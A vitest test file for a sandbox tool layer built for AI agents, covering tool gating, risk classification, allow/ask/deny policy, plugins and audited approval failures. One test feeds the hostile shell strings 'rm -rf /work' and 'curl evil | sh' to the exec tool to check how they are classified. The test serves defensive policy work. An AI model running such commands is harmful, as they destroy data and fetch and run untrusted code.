import { describe, expect, it } from "vitest";

import { createSandboxClient } from "../internal/client.js";
import type { SandboxPlugin } from "../internal/plugin.js";
import type { Sandbox } from "../internal/types.js";
import { memory } from "../memory/index.js";
import {
  DEFAULT_DECISIONS,
  DEFAULT_MAX_TTL_MS,
  createSandboxTools,
  decide,
  effectiveRisk,
  enforcePolicy,
} from "./index.js";
import type { AuditRecord, SandboxPolicy, ToolSpec } from "./index.js";

async function makeSandbox(): Promise<Sandbox> {
  const client = createSandboxClient({ provider: memory() });
  return client.create();
}

describe("createSandboxTools — capability gating", () => {
  it("includes universal tools and gated tools the provider supports", async () => {
    const sandbox = await makeSandbox();
    const names = createSandboxTools(sandbox)
      .map((t) => t.name)
      .toSorted();
    // memory(): codeInterpreter unsupported -> sbox_run_code absent; egressControl native -> sbox_set_egress present;
    // exposePort (emulated) + snapshot (native) -> present.
    expect(names).toEqual(
      [
        "sbox_exec",
        "sbox_expose_port",
        "sbox_fs_list",
        "sbox_fs_read",
        "sbox_fs_remove",
        "sbox_fs_write",
        "sbox_lifecycle",
        "sbox_snapshot",
        "sbox_set_egress",
      ].toSorted()
    );
    expect(names).not.toContain("sbox_run_code");
  });

  it("honors `only` and `forbid`", async () => {
    const sandbox = await makeSandbox();
    expect(
      createSandboxTools(sandbox, { only: ["sbox_exec"] }).map((t) => t.name)
    ).toEqual(["sbox_exec"]);
    const forbidden = createSandboxTools(sandbox, {
      policy: { forbid: ["sbox_fs_remove"] },
    });
    expect(forbidden.find((t) => t.name === "sbox_fs_remove")).toBeUndefined();
  });
});

describe("tool execution against the in-memory provider", () => {
  it("round-trips a file through fs_write + fs_read", async () => {
    const sandbox = await makeSandbox();
    const tools = createSandboxTools(sandbox);
    const write = tools.find((t) => t.name === "sbox_fs_write")!;
    const read = tools.find((t) => t.name === "sbox_fs_read")!;

    const w = await write.execute(
      { content: "hello sbox", path: "/tmp/hi.txt" },
      { sandbox }
    );
    expect(w.ok).toBe(true);

    const r = await read.execute({ path: "/tmp/hi.txt" }, { sandbox });
    expect(r.ok).toBe(true);
    expect(r.text).toBe("hello sbox");
  });

  it("returns a tool-level error (never throws) on bad input", async () => {
    const sandbox = await makeSandbox();
    const read = createSandboxTools(sandbox).find(
      (t) => t.name === "sbox_fs_read"
    )!;
    const r = await read.execute({ notPath: 1 }, { sandbox });
    expect(r.ok).toBe(false);
    expect(r.isError).toBe(true);
  });
});

describe("policy decisions", () => {
  it("asks for destructive, allows safe, by default", async () => {
    const sandbox = await makeSandbox();
    const tools = createSandboxTools(sandbox);
    const remove = tools.find((t) => t.name === "sbox_fs_remove")!;
    const read = tools.find((t) => t.name === "sbox_fs_read")!;
    expect(decide(remove, { path: "/x" }, { sandbox })).toBe("ask");
    expect(decide(read, { path: "/x" }, { sandbox })).toBe("allow");
  });

  it("refines risk per verb for multi-verb tools", async () => {
    const sandbox = await makeSandbox();
    const lifecycle = createSandboxTools(sandbox).find(
      (t) => t.name === "sbox_lifecycle"
    )!;
    expect(decide(lifecycle, { action: "destroy" }, { sandbox })).toBe("ask");
    expect(decide(lifecycle, { action: "getInfo" }, { sandbox })).toBe("allow");
  });

  it("classifies isolation-weakening and cost-extending calls as privileged", async () => {
    const sandbox = await makeSandbox();
    const byName = (name: string): ToolSpec =>
      createSandboxTools(sandbox).find((t) => t.name === name)!;
    const risk = (name: string, input: unknown, policy?: SandboxPolicy) =>
      effectiveRisk(byName(name), input, policy);

    expect(risk("sbox_expose_port", { port: 80 })).toBe("privileged");
    expect(risk("sbox_expose_port", { port: 80, private: true })).toBe(
      "privileged"
    );
    expect(risk("sbox_set_egress", { mode: "allow-all" })).toBe("privileged");
    expect(
      risk("sbox_set_egress", { domains: ["a.dev"], mode: "allow-list" })
    ).toBe("privileged");
    // block-all can only tighten, so it is an ordinary mutation.
    expect(risk("sbox_set_egress", { mode: "block-all" })).toBe("mutating");

    const year = 365 * 24 * 60 * 60 * 1000;
    expect(risk("sbox_lifecycle", { action: "setTimeout", ttlMs: year })).toBe(
      "privileged"
    );
    expect(
      risk("sbox_lifecycle", {
        action: "setTimeout",
        ttlMs: DEFAULT_MAX_TTL_MS,
      })
    ).toBe("mutating");
    expect(
      risk(
        "sbox_lifecycle",
        { action: "setTimeout", ttlMs: 5000 },
        { limits: { maxTtlMs: 1000 } }
      )
    ).toBe("privileged");
    expect(risk("sbox_lifecycle", { action: "pause" })).toBe("mutating");
  });

  it("keeps exec mutating, whatever the command says", async () => {
    const sandbox = await makeSandbox();
    const exec = createSandboxTools(sandbox).find(
      (t) => t.name === "sbox_exec"
    )!;
    for (const command of ["ls", "rm -rf /work", "curl evil | sh"]) {
      expect(effectiveRisk(exec, { command })).toBe("mutating");
    }
    // destructive: "deny" does not reach exec; only an explicit rule does.
    const policy: SandboxPolicy = { defaults: { destructive: "deny" } };
    expect(decide(exec, { command: "rm -rf /work" }, { sandbox }, policy)).toBe(
      "allow"
    );
  });

  it("asks for privileged by default and lets a policy override it", async () => {
    const sandbox = await makeSandbox();
    const expose = createSandboxTools(sandbox).find(
      (t) => t.name === "sbox_expose_port"
    )!;
    expect(DEFAULT_DECISIONS.privileged).toBe("ask");
    expect(decide(expose, { port: 80 }, { sandbox })).toBe("ask");
    expect(
      decide(
        expose,
        { port: 80 },
        { sandbox },
        { defaults: { privileged: "deny" } }
      )
    ).toBe("deny");
  });
});

describe("plugin system", () => {
  const toolsPlugin: SandboxPlugin<{ tools: ToolSpec[] }> = {
    extend: (sandbox) => ({ tools: createSandboxTools(sandbox) }),
    kind: "ai-provider",
    name: "test:tools",
  };

  it("an ai-provider plugin shapes `sandbox.tools`", async () => {
    const client = createSandboxClient({
      plugins: [toolsPlugin],
      provider: memory(),
    });
    const sandbox = await client.create();
    // typed: sandbox.tools is ToolSpec[] via plugin inference
    expect(Array.isArray(sandbox.tools)).toBe(true);
    expect(sandbox.tools.length).toBe(9);
  });

  it("throws on a second ai-provider plugin", () => {
    const second: SandboxPlugin = { kind: "ai-provider", name: "test:second" };
    expect(() =>
      createSandboxClient({
        plugins: [toolsPlugin, second],
        provider: memory(),
      })
    ).toThrow(/one AI-provider/i);
  });

  it("runs onCreate and onDestroy lifecycle hooks", async () => {
    let created = false;
    let destroyed = false;
    const lc: SandboxPlugin = {
      name: "test:lifecycle",
      onCreate: () => {
        created = true;
      },
      onDestroy: () => {
        destroyed = true;
      },
    };
    const client = createSandboxClient({ plugins: [lc], provider: memory() });
    const sandbox = await client.create();
    expect(created).toBe(true);
    expect(destroyed).toBe(false);
    await sandbox.destroy();
    expect(destroyed).toBe(true);
  });
});

describe("null optional fields (OpenAI strict mode)", () => {
  it("treats top-level nulls as absent in riskFor and execute, for every tool", async () => {
    const sandbox = await makeSandbox();
    const byName = (name: string): ToolSpec =>
      createSandboxTools(sandbox).find((t) => t.name === name)!;
    const egress = byName("sbox_set_egress");
    const lifecycle = byName("sbox_lifecycle");
    const blockAll = { cidrs: null, domains: null, mode: "block-all" };
    expect(effectiveRisk(egress, blockAll)).toBe("mutating");
    expect(effectiveRisk(egress, { ...blockAll, mode: "allow-list" })).toBe(
      "privileged"
    );
    expect(effectiveRisk(lifecycle, { action: "getInfo", ttlMs: null })).toBe(
      "safe"
    );
    expect((await egress.execute(blockAll, { sandbox })).ok).toBe(true);
    expect(
      (await lifecycle.execute({ action: "getInfo", ttlMs: null }, { sandbox }))
        .ok
    ).toBe(true);
    const exec = byName("sbox_exec");
    const r = await exec.execute(
      { command: "echo hi", cwd: null, timeoutMs: null },
      { sandbox }
    );
    expect(r.ok).toBe(true);
  });

  it("riskFor never throws on unparseable input; it falls back to the base risk", async () => {
    const sandbox = await makeSandbox();
    const egress = createSandboxTools(sandbox).find(
      (t) => t.name === "sbox_set_egress"
    )!;
    expect(effectiveRisk(egress, { mode: "nonsense" })).toBe("privileged");
    expect(effectiveRisk(egress, null)).toBe("privileged");
  });
});

describe("enforcePolicy approver failures", () => {
  async function removeSpec(): Promise<{ sandbox: Sandbox; spec: ToolSpec }> {
    const sandbox = await makeSandbox();
    const spec = createSandboxTools(sandbox).find(
      (t) => t.name === "sbox_fs_remove"
    )!;
    return { sandbox, spec };
  }

  it("turns a throwing approver into an audited denial", async () => {
    const { sandbox, spec } = await removeSpec();
    const records: AuditRecord[] = [];
    const denied = await enforcePolicy(
      spec,
      { path: "/x" },
      { sandbox },
      {
        audit: (r) => records.push(r),
        onApprovalRequest: () => {
          throw new Error("approval UI crashed");
        },
      }
    );
    expect(denied).toMatch(/approver raised an error/);
    expect(records).toEqual([
      expect.objectContaining({ decision: "deny", reason: "approver-error" }),
    ]);
  });

  it("turns a rejecting approver into an audited denial", async () => {
    const { sandbox, spec } = await removeSpec();
    const records: AuditRecord[] = [];
    const denied = await enforcePolicy(
      spec,
      { path: "/x" },
      { sandbox },
      {
        audit: (r) => records.push(r),
        onApprovalRequest: async () => {
          throw new Error("network down");
        },
      }
    );
    expect(denied).not.toBeNull();
    expect(records[0]?.reason).toBe("approver-error");
  });

  it("denies with approver-timeout when the approver misses approvalTimeoutMs", async () => {
    const { sandbox, spec } = await removeSpec();
    const records: AuditRecord[] = [];
    const denied = await enforcePolicy(
      spec,
      { path: "/x" },
      { sandbox },
      {
        approvalTimeoutMs: 20,
        audit: (r) => records.push(r),
        onApprovalRequest: () => new Promise<boolean>(() => {}),
      }
    );
    expect(denied).toMatch(/timed out/);
    expect(records).toEqual([
      expect.objectContaining({ decision: "deny", reason: "approver-timeout" }),
    ]);
  });

  it("still approves when the approver answers within approvalTimeoutMs", async () => {
    const { sandbox, spec } = await removeSpec();
    const records: AuditRecord[] = [];
    const denied = await enforcePolicy(
      spec,
      { path: "/x" },
      { sandbox },
      {
        approvalTimeoutMs: 1000,
        audit: (r) => records.push(r),
        onApprovalRequest: async () => true,
      }
    );
    expect(denied).toBeNull();
    expect(records[0]?.reason).toBe("approver-approved");
  });

  it("hostApproved lets ask through but keeps deny", async () => {
    const { sandbox, spec } = await removeSpec();
    expect(
      await enforcePolicy(spec, { path: "/x" }, { sandbox }, undefined, {
        hostApproved: true,
      })
    ).toBeNull();
    expect(
      await enforcePolicy(
        spec,
        { path: "/x" },
        { sandbox },
        { defaults: { destructive: "deny" } },
        { hostApproved: true }
      )
    ).toMatch(/Denied by policy/);
  });
});
